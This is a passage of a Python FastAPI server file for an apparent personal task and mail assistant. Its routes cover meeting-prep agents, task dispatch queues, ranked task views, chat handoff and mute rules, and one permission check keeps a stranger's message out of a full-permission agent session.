        if not m or m.get('TaskId') != tid: raise HTTPException(404, 'that message is not on this task')
    else:
        m = next((x for x in reversed(messages)
                  if x.get('Status') != 'context' and x.get('Direction') != 'out'), None)
    if not m: raise HTTPException(422, 'this task has no incoming message to answer')
    rv = store.pending_review(tid, 'clarification')
    if rv:
        rid = rv['ReviewId']
    else:
        rid = store.add_review({'TaskId': tid, 'MessageId': m['MessageId'], 'Kind': 'clarification',
                                'Status': 'pending', 'DraftText': text,
                                'Reason': 'the agent needs missing information from the sender'})
    store.save_review_draft(rid, text)            # the question as written: the card shows it, his press sends it
    store.add_comment(tid, ACTOR, 'human', 'Clarification drafted for the sender; waiting for your approval on the task.')
    store.audit('review', rid, 'clarification_drafted', ACTOR, detail={'message_id': m['MessageId']})
    return {'reviewId': rid, 'taskId': tid, 'draft': text}

@app.post('/api/tasks/{tid}/answer')
def answer_to_agent(tid: int, body: dict):
    """Type an attached message's text into the task's live agent session - the person
    answered the very question the agent is waiting on. The 'ask' mode's one click."""
    m = store.get_message(int((body or {}).get('message_id') or 0))
    if not m or m.get('TaskId') != tid: raise HTTPException(404, 'that message is not on this task')
    from . import terminal, origin
    # a full-permission session is the one a stranger's words must never be typed into (its reviewer is the bypass)
    if origin.of_message(store, m)[0] == 'stranger' and terminal.mode_of_task(tid) not in ('', 'auto'):
        raise HTTPException(409, "this session runs with full permissions - start it again and it will run in auto mode, then hand it the stranger's message")
    try: handed = terminal.say_to_task(store, tid, m, ACTOR)
    except origin.Refusal as e: raise HTTPException(409, str(e))
    if not handed:
        raise HTTPException(422, 'no live agent session on this task - start one and it gets the thread anyway')
    return {'ok': True}

@app.get('/api/calendar/today')
def calendar_today():
    """Today's meetings with who is in them and what they are about - the digest panel's strip."""
    from . import calendar as cal
    try: return cal.today(store, fetch=False)          # ...what is kept: the kept lists' clock reads the calendars (keptlists)
    except Exception as e: return {'date': None, 'now': None, 'events': [], 'tz': None, 'errors': [str(e)[:200]]}

def prep_key(start, subject) -> str:
    """What ties a prep row to the invite it is about: the prep message's conversation id. (The Timeline drew a prep
    under its meeting by building the same string; it went with the Timeline, 2026-10-15.)"""
    return f"calendar:{start or ''}:{(subject or 'the meeting').strip()[:120]}"

class MeetingPrepBody(BaseModel):
    """The event as the page already has it, plus what the owner wants done about it."""
    subject: str | None = None; start: str | None = None; end: str | None = None
    where: str | None = None; organizer: str | None = None; who: list[str] = []
    about: str | None = None; link: str | None = None; status: str | None = None
    all_day: bool = False
    instruction: str | None = None
    # kept so a page loaded before the switch to the chat assistant still posts cleanly; the
    # prep conversation picks its own provider inside the workspace
    agent: str | None = None; model: str | None = None

@app.post('/api/calendar/prep')
def calendar_prep(body: MeetingPrepBody):
    """"Get me ready for this one": the meeting, handed to an agent with your
    own prompt. The invite (when, where, who, what it says) becomes the task's context and your
    prompt is the ask, so the session opens already knowing which meeting it is about.

    It opens the ASSISTANT'S CHAT, not a coding session (owner, 2026-09-01). Getting ready for
    a meeting is reading, checking and thinking - there is no checkout to work in, and a CLI in
    the agent's own folder was the wrong tool wearing the right name. Kind `general` plus the ask
    tag is exactly what the Board and + New create, so the chat opens with the brief already
    asked (website/src/newTask.js, GeneralWorkspace).
    """
    tid = _prep_task(body, (body.instruction or '').strip() or 'Get me ready for this meeting.')
    return {'taskId': tid, 'ref': task_ref(tid), 'agent': 'assistant', 'chat': True}

# PREPARE (the owner, 2026-10-25: "add prepare that creates agent to research about person and topic through your mails"): the
# meeting card's button. An agent - the general profile - reads what the saved mail and chats say about each person on the invite
# and about its subject, and its answer is the brief, filed on the meeting's own task. It reads and writes to nobody.
PREPARE_ASK = ("Prepare me for this meeting. Research the people on the invite and its subject through my saved mail and chats in "
               "Taskuary: who each person is to me, what we last said to each other, what is still open between us, and what has been "
               "said about the subject. Answer with a SHORT brief: what needs to be done for it, a line or two per person, the open questions, "
               "and what I should be ready to answer. Write to nobody.")

@app.post('/api/calendar/prepare')
def calendar_prepare(body: MeetingPrepBody, background: BackgroundTasks):
    """Prepare on a meeting card: the meeting's task, opened at once, and the general agent started on it behind the answer - what the saved mail
    says about its people and subject read first (the owner, 2026-12-28: "should be instant": that search was 3 of the press's 4.4 seconds).
    Pressed once its agent is on it - on its way, at work or done - it is that task again; words said with it are his line to that agent."""
    from . import chatlog, general, mailsearch
    from .calendar import prep_task
    subject, said = (body.subject or 'the meeting').strip()[:120], (body.instruction or '').strip()
    tid, new = prep_task(store, body.start, subject), False
    if not tid: tid, new = _prep_task(body, f'{said}\n\n{PREPARE_ASK}' if said else PREPARE_ASK), True
    elif turnend.starting(store, tid) or general.history(store, tid) or (live := hub_term.session_for(tid)) and live.alive:
        if said: general.to_agent(store, tid, said, ACTOR, frm='owner', wait=False)
        return {'started': False, 'existing': True, 'taskId': tid, 'ref': task_ref(tid)}
    go = DispatchBody(kind='general')
    if why := _no_brain(store.get_task(tid), go): _start_refused(tid, go, why)
    chatlog.opener(store, tid); turnend.start(store, tid)
    def start():
        try:
            if new and (reads := mailsearch.meeting_reads(store, [*(body.who or []), *([body.organizer] if body.organizer else [])], subject)):
                store.update_task(tid, {'Summary': f"{store.get_task(tid)['Summary']}\n\nWHAT YOUR SAVED MAIL ALREADY SAYS "
                                                   f"(ids open with `taskuary --message ID`):\n{mailsearch.says(reads)}"}, ACTOR)
            dispatch_task(tid, go, background)
        # ...a start that failed is on its task already, with its way on (_start_refused) - nobody waits on this answer
        except Exception as e: logger.warning(f'task {tid}: the meeting\'s agent did not start - {e}')
        finally: turnend.unstart(store, tid)
    background.add_task(start)
    return {'dispatch': 'assistant', 'started': True, 'existing': False, 'taskId': tid, 'ref': task_ref(tid)}

def _prep_task(body: MeetingPrepBody, ask: str) -> int:
    from . import calendar as cal, ownwork
    subject = (body.subject or 'the meeting').strip()[:120]
    brief = cal.prep_brief(body.model_dump())
    tid = store.create_task({'Title': f'Prep: {subject}'[:200], 'Summary': f'{ask}\n\n{brief}',
                             'Kind': 'general', 'Tags': ASK_TAG, 'Source': 'calendar',
                             'SourceRef': cal.prep_ref(body.start, subject)}, ACTOR)
    # The row for this work belongs to the INVITE. Left to ownwork.ensure it became a separate
    # line stamped whenever the session happened to open - so a meeting and the prep for it sat an
    # hour apart on a rail that is meant to read as a day. Same ConversationId as the event keys
    # them together, and ensure() then finds a row already here and adds nothing.
    store.add_message({'TaskId': tid, 'ExternalId': f'prep:{tid}', 'ConversationId': prep_key(body.start, subject),
                       'Channel': ownwork.CHANNEL, 'SourceName': ownwork.SOURCE,
                       'Subject': f'Prep: {subject}'[:200], 'FromName': 'You', 'Status': 'routed',
                       'SentAt': datetime.now().strftime('%Y-%m-%d %H:%M:%S'), 'BodyText': ask})
    store.audit('task', tid, 'create_from_meeting', ACTOR, detail={'subject': subject, 'start': body.start})
    return tid

@app.get('/api/calendar/upcoming')
def calendar_upcoming(hours: int = 72, force: bool = False):
    """The Timeline's 'coming up' band: the owner's next events, as the kept lists' clock last read them - `force` asks it to read now."""
    from . import calendar as cal
    if force: keptlists.soon()
    try: return cal.upcoming(store, max(1, min(hours, cal.AHEAD)), fetch=False)
    except Exception as e: return {'events': [], 'tz': None, 'errors': [str(e)[:200]], 'fetched': None}

# ── the funnel: what is being worked, what waits and in what order (rank.py) ────────────
@app.get('/api/funnel')
def funnel(): return rank.funnel(store)

@app.post('/api/funnel/{tid}/pin')
def funnel_pin(tid: int):
    """The owner's override: this one is next. Pinned = top value; it starts at the next free slot."""
    if not any(q['TaskId'] == tid for q in store.queued_dispatches()): raise HTTPException(404, 'that task is not waiting')
    store.set_dispatch_value(tid, rank.PIN, 'pinned by you')
    store.audit('task', tid, 'funnel_pin', ACTOR)
    blackboard.drain_later(store, 0.1)
    return {'ok': True}

@app.post('/api/funnel/{tid}/later')
def funnel_later(tid: int):
    if not any(q['TaskId'] == tid for q in store.queued_dispatches()): raise HTTPException(404, 'that task is not waiting')
    store.set_dispatch_value(tid, rank.LATER, 'pushed back by you')
    store.audit('task', tid, 'funnel_later', ACTOR)
    return {'ok': True}

@app.post('/api/tasks/{tid}/dispatch/retry')
def dispatch_retry(tid: int):
    """The owner's Retry after a start failed or ran out of attempts: a new bounded cycle, tried now (PW-087)."""
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    with store.one_write():
        q = store.get_dispatch(tid)
        if not q: raise HTTPException(404, 'that task has no queued start')
        # Retry retains the last error while waiting for capacity. A fresh capacity wait has none.
        pending = q.get('State') == 'waiting' and q.get('LastError') is not None
        if not pending:
            if not store.dispatch_retry(tid): raise HTTPException(404, 'that task has no queued start')
            store.add_comment(tid, ACTOR, 'human', 'Retrying the start - a fresh set of attempts.')
            store.audit('task', tid, 'dispatch_retry', ACTOR)
    if not pending: blackboard.drain(store)
    return {'ok': True, 'queued': _queued_info(store.get_dispatch(tid))}

@app.delete('/api/tasks/{tid}/dispatch')
def dispatch_cancel(tid: int):
    """Cancel queued start: the pending dispatch goes; the task is neither deleted nor completed (PW-087)."""
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    if not store.get_dispatch(tid): raise HTTPException(404, 'that task has no queued start')
    store.clear_dispatch(tid)
    # ...and the agent comes off it: left assigned, the card still read "waiting to start - nothing has started it"
    # (A5, 2026-09-25). The task is yours; Send to agent hands it on again.
    if str((store.get_task(tid) or {}).get('Assignee') or '').startswith('agent:'):
        store.update_task(tid, {'Assignee': None}, ACTOR)
    store.add_comment(tid, ACTOR, 'human', 'Cancelled the queued start - the task stays on your list.')
    store.audit('task', tid, 'dispatch_cancel', ACTOR)
    return {'ok': True}

@app.post('/api/funnel/rerank')
def funnel_rerank(): return {'updated': rank.rerank(store, force=True)}

# ── the pipe and the concierge (funnel.py, concierge.py): what comes next, said out loud ──────
class SettleBody(BaseModel): key: str; verb: str = 'done'; hours: float | None = None; only: str | None = None; read: bool = False; shown: dict | None = None; fyi: int | None = None; pressed: str | None = None; since: str | None = None
class SurfaceBody(BaseModel):
    key: str | None = None
    only: str | None = None
    from_key: str | None = None         # the row the page had on screen: Next moves from IT (railwalk.next), never from a captured pick
    press: str | None = None            # one press, one answer: a repeat gets the same one and no second line
    read: list[str] = []                # rows read on a page open over the table (the Reports page, 2026-10-30)
    fyi: int | None = None              # how many plain FYI rows the page wants whole in the rail that rides along (funnel.page_fyi)
    since: str | None = None            # the rail the page holds (SettleBody.since)
class DrawnMove(BaseModel):
    """The page's last move as he saw it (website/src/moveTiming.js), in ms from his press: `press` finds its answer's line in the log."""
    press: str = Field('', max_length=40, pattern=r'^[\w-]*$'); how: str = Field('', max_length=12, pattern=r'^[\w-]*$')
    queued: int = 0; ahead: int | None = None; landed: int | None = None; answered: int | None = None; drawn: int | None = None
    def told(self) -> str: return ', '.join(f'{k}={v}' for k, v in self.model_dump().items())
class RailWalkBody(BaseModel):
    was: DrawnMove | None = None
    from_key: str | None = None; key: str | None = None; press: str | None = None; how: str | None = None
    note: str | None = None; until: str | None = None; read: list[str] = []; level: str | None = None; fyi: int | None = None
    pressed: str | None = None; since: str | None = None
    light: bool = False                 # the move's answer without the rail: the page reads it behind (NEXT TURNS BLUE AS THE MOVE SAVES)
    away: bool = False                  # a close whose row is no longer the one on the page's table: the act, and no move (railwalk.leave)
    have: dict[str, str] | None = None  # {task id: the name of the open the page holds of it} - a move onto it sends none (_walk_answer)
    back: bool = False                  # a search pick: an item off the rail comes back onto it, unread (railwalk.open)
class ConciergeActBody(BaseModel): key: str; verb: str; hours: float | None = None

def _encoded(content) -> Response:
    """An answer that carries the pile, encoded HERE on the request's worker thread. Handed back as a dict, FastAPI runs
    jsonable_encoder over it on the event loop: 0.2-1.2 s for a big mailbox's 3 MB pile, during which every other request
    waits, index.html included (perf 2026-10-19). Byte for byte what JSONResponse renders; anything json cannot take goes
    through jsonable_encoder exactly as before."""
    from fastapi.encoders import jsonable_encoder
    return Response(json.dumps(content, ensure_ascii=False, allow_nan=False, indent=None, separators=(',', ':'),
                               default=jsonable_encoder).encode('utf-8'), media_type='application/json')


def _pile_payload(force: bool = False, current: str = None, only: str = None,
                  include_surfaced: bool = False, exclude: str = None, fyi: int = None, since: str = None, wait: bool = True,
                  held: bool = False) -> dict:
    """The pile as the page draws it, with the walk beside it (railwalk.peek): where the walk stands and the rows Back and Next would
    bring. One road for the GET, for the turn that carries the
    rail in its answer, and for the settle that does the same. `since`: the rail the page holds - answered with what moved from it.
    `wait` False (the page's own plain read, never a press's answer): while a build runs, the rail last built, under its own stamps.
    `held` (a walk move's answer): the rail last built with the rows the move holds as its rows (railwalk._known) - never a build."""
    from . import funnel, funnel_presentation, railwalk
    started, seen = time.time(), live_bus.seq()
    plain = not (current or only or include_surfaced or exclude)         # ...the page's own rail, nothing it holds or filters
    # ...before this run has built a rail, the page draws the one the last run sent it (funnel.kept), with the walk on its rows: Back and
    # Next lit at once, a press acting on the built rail as ever. Its build wakes the page when done
    if not force and plain and (kept := funnel.kept(store)) is not None:
        if not funnel.building():          # ...a start with no build running yet (the warm reads' waits on the new chat)
            threading.Thread(target=lambda: (_walk_settled(), funnel.pile(store)), daemon=True, name='taskuary-kept-rail').start()
        try: walk = railwalk.peek(store, ACTOR, rows=kept['items'])
        except Exception as e: logger.debug(f'no walk beside the kept rail: {e}'); walk = None
        return funnel_presentation.since(store, {**kept, 'generated_at': int(started * 1000), 'walk': walk}, since)
    # funnel.pile owns invalidation and single-flight across open tabs; the walk reads that same cached build, never a second one
    cached = funnel.known_with(store, railwalk._known(store)) if held else funnel.pile(store, force=force, wait=wait)
    # generated_at: when this read BEGAN (server clock, ms) - the page compares it to its live events
    # to know which writes this read already saw (funnelPile.coveredByReload); transient, outside the revision
    # live_seq: the newest write stamp the rows were built after (live.seq) - the cached build's own when the cache answered
    # ...and NOT the pile's by-the-way alerts nor the watcher's transitions: those are the phone's (remote_assistant.push_alerts). On the
    # desk a task's news is its rail row and the task itself, and the Assistant hears none of it (the owner, 2026-11-10: "the agents
    # don't tell the assistant anything unless you ask assistant questions")
    p = {**{k: v for k, v in cached.items() if k not in ('alerts', 'events', 'stood')}, 'display_revision': None,
         'generated_at': int(cached.get('stood', started) * 1000), 'live_seq': cached.get('live_seq', seen)}
    # ...and what the page is HOLDING: an item whose review was decided (or whose task closed)
    # leaves the pile, and nothing told the page - so a sent reply sat on the table as
    # "reply pending" for as long as the tab stayed open (the owner, 2026-09-03). Looked up in the build the pile came from.
    # ...with the one move its row fills (rulebook.recommended) - on the item on the table alone: only its row draws buttons, and the read
    # is a few rows a card. A copy, never the cached card; an idea is the Advisor's own row and carries none
    if current:
        from . import rulebook
        cur = funnel.worn(store, funnel.next_item(store, current, items=funnel.full_items(store)))
        p = {**p, 'current': {**cur, 'recommended': rulebook.recommended(store, cur, unlit=True)} if cur and cur.get('kind') != 'idea' else cur}
    try: walk = railwalk.peek(store, ACTOR, rows=cached['items'])      # ...on the rows this answer carries: a write since is the next read's, never a second build here
    except Exception as e: logger.debug(f'no walk beside the rail: {e}'); walk = None
    p['walk'] = walk
    # `fyi`: the page's own rail pages its plain FYI tail (funnel.page_fyi). Whatever is on the table or drawn next is sent whole.
    if fyi is not None:
        below = (walk or {}).get('below') or ''
        p = funnel.page_fyi(p, max(0, int(fyi)), keep=(current, exclude, (walk or {}).get('on'), below,
                                                       *((walk or {}).get('members') or ()), *railwalk.members_of(below)))
    p = funnel.present(store, p)
    # ...with a task open too: he always has one, and the list kept was the last one read with none (his start, 2026-12-29)
    if not (only or include_surfaced or exclude or held): funnel.keep(store, {k: v for k, v in p.items() if k not in ('walk', 'current')})
    return funnel_presentation.since(store, p, since)

def _pile_along(only: str = None, include_surfaced: bool = False, exclude: str = None, fyi: int = None, force: bool = True,
                since: str = None, held: bool = False) -> dict | None:
    """The rail read once after a write and carried in that write's answer, so the page holds it
    instead of asking for the same rows again (design B, 2026-09-17: a press of Next was two of these
    reloads at 1.5-2 s each). Scoped the way the page will hold it. Never the answer's failure: the
    page falls back to its own load when nothing rides along."""
    try: return _pile_payload(force=force, only=only, include_surfaced=include_surfaced, exclude=exclude, fyi=fyi, since=since, held=held)
    except Exception as e:
        logger.debug(f'the pile did not ride along: {e}'); return None

@app.get('/api/funnel/old')
def funnel_old(hours: int = 24):
    "What clearing everything older than `hours` would close, mark read and leave - and the very rows, which the press names (concierge.old_items)."
    from . import concierge, funnel
    return concierge.old_items(store, max(1, hours), pipe=funnel.pile(store, quiet=True).get('items') or [])          # ...the rail as kept: a count builds nothing


@app.get('/api/funnel/pile')
def funnel_pile(force: bool = False, current: str = None, only: str = None,
                include_surfaced: bool = False, exclude: str = None, fyi: int = None, since: str = None):
    """The ranked pile the Assistant page draws: next-first, every item with the words it rests
    on, plus the alerts that interrupt. Cached a few seconds - it is polled while the page is open."""
    try: return _encoded(_pile_payload(force, current, only, include_surfaced, exclude, fyi, since, wait=force))
    except processing_all.AllError as error:
        raise HTTPException(error.status, error.detail) from error

@app.get('/api/metachat')
def metachat_read(rev: str = '', since: float = 0):
    """What waits on the owner across all tasks, and his conversation there (metachat.snapshot). `rev`: the read the page holds - unchanged, only its name comes back. A read and no more: no turn starts, nothing is marked read."""
    from . import metachat, remote_assistant
    if not rev and not remote_assistant.elsewhere(store): metachat.ready(store)          # ...his page opening
    return _revisioned({**metachat.snapshot(store, since), 'elsewhere': remote_assistant.elsewhere(store)}, rev)

def _talks_here():
    "One channel at a time: while he talks to the coordinator on his phone, the tab answers nothing - Walk it here (concierge/handoff/end) brings it back."
    from . import buttons, remote_assistant
    if on := remote_assistant.elsewhere(store): raise HTTPException(409, f"You are talking on {on['label']}. Press {buttons.label('walk_here')} first.")

class MetaTurnBody(BaseModel): line_id: str; text: str = ''; attachments: list[str] = []; to: int | None = None; target: str | None = None; at: str | None = None
class MetaPressBody(BaseModel): tid: int | None = None; again: bool = False

@app.post('/api/metachat/turn')
def metachat_turn(body: MetaTurnBody):
    "His line in MetaChat, once by its name (metachat.turn): the Assistant's to read, or straight to the task he addressed it to (`to`)."
    from . import concierge, general, metachat
    _talks_here()
    files = prompt_images(body.attachments)
    if gone := [f for f in body.attachments if not prompt_images([f])]: raise HTTPException(422, f'{concierge._named(gone)} is no longer here, so nothing was sent. Attach it again.')
    try: return metachat.turn(store, body.line_id, body.text, files, body.to, body.target, at=body.at)
    except general.Stale as e: raise HTTPException(409, str(e))
    except ValueError as e: raise HTTPException(422, str(e))

class MetaFocusBody(BaseModel): do: str; id: str | None = None; tid: int | None = None; word: dict[str, dict] | None = None; done: bool = False; said: str | None = None; line_id: str | None = None; unseen: list[str] = []

@app.post('/api/metachat/focus')
def metachat_focus(body: MetaFocusBody):
    """What stands on his table in MetaChat (metawalk). `begin`: walk me through it all; `show`: that decision (`id`); `bring`: the task `tid`, from a link in what was said; `on`: where what stood there is through
    with, bring the next - reads and closes nothing; `word`: what he chose so far on the list `id`; `did`: a card on `id` did what he pressed, and it may be through with; `move`: his Next on the card `id`, or its Mark done (`done`); `settle`: his `word` on each task gone through together
    there; `reopen`: what that move put down is back - `tid`, of several; `clear_old`: what the row `id` counted goes; `fresh`: New chat."""
    from . import metachat, metawalk
    _talks_here(); metachat.PRESS.set(body.line_id)
    his = {'said': (body.said[:120], body.line_id)} if body.said else {}          # ...the words on what he pressed, his line there as one he typed is
    if body.do == 'bring':          # ...a task he opened from words said here, here
        if not body.tid or not metawalk.bring_up(store, tid=body.tid): raise HTTPException(409, 'That is not on your list now.')
    elif body.do in ('reopen', 'show', 'settle', 'word', 'move', 'fresh', 'clear_old'):
        try: metawalk.fresh(store) if body.do == 'fresh' else metawalk.clear_old(store, body.id, **his) if body.do == 'clear_old' else metawalk.move(store, body.id, body.done, unseen=body.unseen, **his) if body.do == 'move' else metawalk.show(store, body.id, **his) if body.do == 'show' else metawalk.word(store, body.id, body.word or {}) if body.do == 'word' else metawalk.reopen(store, body.id, body.tid) if body.do == 'reopen' else metawalk.settle(store, body.id, body.word or {}, **his)
        except LookupError as e: raise HTTPException(409, e.args[0])
    elif body.do == 'did': metawalk.did(store, body.id)
    elif body.do in ('begin', 'on'): (metawalk.begin if body.do == 'begin' else metawalk.advance)(store, **his)
    else: raise HTTPException(422, 'no such move')
    return {'ok': True}

@app.websocket('/api/metachat/voice/ws')
async def metachat_voice(ws: WebSocket):
    "He talks to MetaChat and hears it (livevoice): what he says is his line there, so this door is his page's alone - never a session's, whatever token it holds."
    from . import livevoice
    if not _ws_ok(ws) or guard.AGENT in (guard.scope_of(cfg['server'], h) for h in (ws.headers, {'X-Taskuary-Token': ws.query_params.get('token')})): return await ws.close(code=4401)
    await ws.accept(); await livevoice.serve(ws, store)

@app.post('/api/metachat/line/{lid}')
def metachat_press(lid: str, body: MetaPressBody):
    "His press under a line of his: to task `tid`, read `again`, or let go."
    from . import metachat
    _talks_here()
    if not metachat.press(store, lid, body.tid, body.again): raise HTTPException(409, 'That line was moved on already.')
    return {'ok': True}

@app.post('/api/funnel/settle')
def funnel_settle(body: SettleBody):
    from . import concierge, funnel, general
    # `read` rides only on 'surfaced': the Assistant Game's Next is the chat's Next - shown is read (2026-09-06)
    # `shown`: the card's {key: view_revision}, so what landed after it was drawn stays unread (funnel.settle)
    # ...HIS PRESS, AND THE BADGE IT WEARS, ONE TRANSACTION (store.one_write, the owner 2026-12-09: "it should be one no?")
    try:
        with store.one_write():
            out = funnel.settle(store, body.key, body.verb, ACTOR, body.hours, read=body.read and body.verb == 'surfaced', shown=body.shown)
            # ...and the card wears what its press did, from the server too, so a reload draws it: "All read, next" on an fyi batch folded with
            # its badge on the page and lost it on the next read - this road, not Next's, is the one its button takes (concierge._stamp_next)
            # ...a button's own word, never free text: anything else is not a press of this app's
            if body.verb in ('done', 'later', 'skip') and body.pressed and body.pressed in buttons.labels():
                concierge._stamp_next(store, general.dock_task(store, ACTOR)[0]['TaskId'], body.key, body.pressed)
    except ValueError as e: raise HTTPException(422, str(e))
    if body.verb in ('done', 'later', 'skip'):                              # settled: the row leaves the rail; the table is the walk's (railwalk)
        # ...answered with the rail it can have at once, as the walk's light answer is: forced, Mark done waited out a whole rebuild of a
        # rail its own write had just made stale (6 s p50, 48 s at 300 mails, 2026-11-24). Nothing warm, nothing rides: the page reads it behind
        out = {**out, 'pile': _pile_along(only=body.only, fyi=body.fyi, force=False, since=body.since) if funnel.warm(store) else None}
    return _encoded(out)

@app.get('/api/concierge')
def concierge_state():
    """The conversation as it stands: the dock task, its turns with their cards, the AI choices."""
    from . import concierge, general
    task, _ = general.dock_task(store, ACTOR)
    options = general.provider_options(store)
    pick = concierge.pick(store)
    chosen = next((o for o in options if o['pick'] == pick), None)
    model = concierge.model_of(store) or (chosen or {}).get('model') or ''
    if pick.startswith('cli:') and not concierge.model_of(store):
        model = concierge.ASSISTANT_DEFAULT.get(re.split(r'[\\/]', str((chosen or {}).get('label') or pick[4:])).pop().split(' ')[0].lower(), model) or model
    from . import remote_assistant
    msgs, cur = concierge.history(store, task['TaskId']), concierge.restore_current(store, task['TaskId'])
    # ...and the row on the table is the chat's last line where it keeps none of it: a press on the desk writes no line (railwalk._present),
    # and the page draws the table's card as a line of its chat - a reload stood on a ringed row over an empty table
    named = lambda c: isinstance(c, dict) and (c.get('key') == cur['key'] or cur['key'] in (c.get('aliases') or ()))
    if cur and not any(named(m.get('card')) for m in msgs):
        msgs = [*msgs, {'id': 'table', 'role': 'assistant', 'text': '', 'options': [], 'card': cur | {'chips': concierge.chips_for(store, cur)}, 'at': None}]
    return {'task': task, 'ref': task_ref(task['TaskId']), 'messages': msgs,
            # the persisted Current, validated against the pile - never the last card of the history (PW-162)
            'current': cur,
            'providers': general.brain_options(store, keep=pick), 'pick': pick,
            'provider': (chosen or {}).get('label') or pick, 'model': model,
            # the chats this walk can be handed to, and the one it is in right now
            'doorways': remote_assistant.doorways(store), 'handoff': remote_assistant.walk_status(store),
            # the demo's own brain is a script (demo.brain): "No AI connected" over a chat that answered was a lie (the UX walk, 2026-10-22)
            'scripted': demo.enabled()}

class ConciergeHandoffBody(BaseModel):
    channel: str
    mode: str = 'desktop'

# NO DESKTOP LOCK WHILE THE WALK IS ON THE PHONE (the owner, 2026-10-23: "we used to have that if we were talking on the phone it
# would lock the screen on desktop but we should probably get rid of that"): every desktop turn below runs as it would without a
# hand-off, and the tab follows the walk's Current. A reply answered twice is still refused at the act (operations' revision pin,
# verdicts.decide's pending check).

@app.post('/api/concierge/handoff')
def concierge_handoff(body: ConciergeHandoffBody):
    """Send the walk to a chat the owner already has connected: it says hello there. The tab keeps working."""
    from . import remote_assistant
    try: return remote_assistant.start_handoff(store, body.channel, ACTOR, mode=body.mode)
    except ValueError as e: raise HTTPException(422, str(e))
    except RuntimeError as e: raise HTTPException(502, str(e))       # the bridge or the bot could not be reached

@app.post('/api/concierge/handoff/end')
def concierge_handoff_end():
    """Take it back: the chat is told the walk is over there, and the desktop is its own again."""
    from . import remote_assistant
    return remote_assistant.end_handoff(store, ACTOR)

class ConciergeAiBody(BaseModel): pick: str | None = None; model: str | None = None

@app.post('/api/concierge/ai')
def concierge_ai(body: ConciergeAiBody):
    """Which AI speaks on the Assistant tab - configuration, not a tab-local preference. Empty pick =
    back to the default (the CLI agent on its quick gear). A change starts a fresh CLI conversation."""
    from . import concierge, general
    store.set_setting(concierge.AI_KEY, str(body.pick or ''), ACTOR)
    from . import aidefaults
    aidefaults.keep_model(store, concierge.MODEL_KEY, body.model, ACTOR)
    # ...in both of his conversations with it, the desk's and MetaChat's: a turn being written is finished by the AI it began on, and the next
    # one, with no conversation of that AI's to go on with, opens the new one's (clipool._take, a fresh conversation)
    from . import metachat, railwalk
    for seat in ('', metachat.SEAT):
        with railwalk.seated(seat): dock = general.dock_of(store)
        if dock: store.set_setting(f"{concierge.SID_KEY}:{dock['TaskId']}", '', ACTOR)
    return {'pick': concierge.pick(store), 'model': body.model or ''}

@app.get('/api/funnel/mutes')
def funnel_mutes():
    """The standing "stop showing me these" rules - written when the owner sweeps the pipe with a
    reason, or tells us in advance. Listed so they are never a black box, and removable."""
    from . import funnel                      # module-scope `funnel` here is the rank route, not the module
    return {'data': funnel.mutes(store)}

@app.delete('/api/funnel/mutes/{idx}')
def funnel_unmute(idx: int):
    from . import funnel
    rules = funnel.mutes(store)
    if not 0 <= idx < len(rules): raise HTTPException(404, 'no such rule')
    gone = rules.pop(idx)
    store.set_setting(funnel.MUTES_KEY, json.dumps(rules), ACTOR)
    funnel.invalidate()
    store.audit('setting', 0, 'funnel_unmute', ACTOR, 'human', {'rule': gone})
    return {'ok': True, 'data': rules}

@app.post('/api/assistant/dock/new')
def assistant_dock_new():
    """New chat: this conversation is put away and the walk starts afresh, as at a relaunch. Its record stays under its own hidden task; tasks
    and cards are not touched. Clearing only the page would lie: the phone's Assistant is this same conversation."""
    from . import clipool, concierge, general
    from .processing_navigation import chat_change
    with chat_change(store):
        tid = general.dock_task(store, ACTOR)[0]['TaskId']; _fresh_walk(); clipool.close(f'{concierge.LIVE_KEY}:{tid}')
    return {'ok': True}


@app.post('/api/concierge/next')
def concierge_next(body: SurfaceBody = None):
    """The walk's wrapper during the migration (railwalk): with a key, that row opened; without one, the row below `from_key`."""
    from . import concierge
    body = body or SurfaceBody()
    # ...and asks no provider, before it or after it: what arrives comes through its own write and is pushed (the owner, 2026-12-09)
    return _encoded(_with_pile(concierge.surface(store, body.key, actor=ACTOR, from_key=body.from_key, press=body.press, read=body.read), body))


def _pile_rides(out: dict, body) -> bool: return bool((out.get('item') or {}).get('key')) or bool(out.get('over'))


def _with_pile(out: dict, body) -> dict:
    """A walk answer with the rail as the move left it (design B, 2026-09-17) - the next prepared answer in it (railwalk.peek)."""
    if not _pile_rides(out, body): return out
    return {**out, 'pile': _pile_along(fyi=getattr(body, 'fyi', None), since=getattr(body, 'since', None))}


# THE WALK'S OWN ROUTES (railwalk, 2026-10-30): the page sends an action and draws the Answer that comes back - the row, its words and
# chips, where the walk now stands, and the rail as the move left it with the next answer prepared in it.
def _walk_answer(out: dict, body: RailWalkBody, along: bool = True) -> Response:
    # ...the cached rail unless something moved since it was built (funnel.pile's own check: a write anywhere, a worker): forced, a walk
    # move built the whole rail a second time after the one its own writes had already cost it (2026-10-31, 0.5 s a press on a real home)
    # `along=False`: no rail rides, and the page reads it itself once the answer has drawn (AssistantView.landed)
    # NEXT TURNS BLUE AS SOON AS THE MOVE SAVES (the owner, 2026-11-06, revising 11-03's "Next greys until the move lands"): `light` asks
    # for no rail but the cached one when nothing moved - Next waited ~0.5 s on a rebuild the move had just made stale
    from . import funnel, railwalk
    slowwhere.note('press', (body.press or '')[:40]); slowwhere.note('tid', (out.get('item') or {}).get('tid') or 0)
    if body.was: logger.debug(f'a move on the page - {body.was.told()}')
    # NO PRESS BUILDS THE RAIL (the owner, 2026-12-10: "next and back buttons on tasks still takes a good 5 seconds"): the cached rail rides
    # only while nothing moved under it, from every press; else none does and the page reads it behind the answer. A Back or a Done whose
    # answer built it waited 0.2-0.7 s on the count tests' desk, 2-60 s on a real home. The walk's word is whole without it: where it
    # stands, what is behind and the row below, off the rows the move held (railwalk._walk) - never a second look at the rail here
    # ...and an answer not asked `light` (the phone, an older page) still carries a rail where none is warm: the one last built, with the
    # rows the move held as its rows (`held`) - said by the rail's one road, under that build's stamps, never built here
    # ...AND A LIGHT ANSWER CARRIES NO RAIL AT ALL (the owner, 2026-12-14: "next is still not instant why?"): the warm one said against the
    # page's - presented, its FYI paged, encoded - was 90 ms of an idle press, on the one road a busy home never took (an agent's write
    # empties the cache); idle or busy, the page now reads the rail behind the answer, as it already did whenever anything moved
    warm = along and not body.light and funnel.warm(store)
    pile = _pile_along(fyi=body.fyi, force=False, since=body.since, held=not warm) \
        if warm or along and not body.light and funnel.known(store) else None
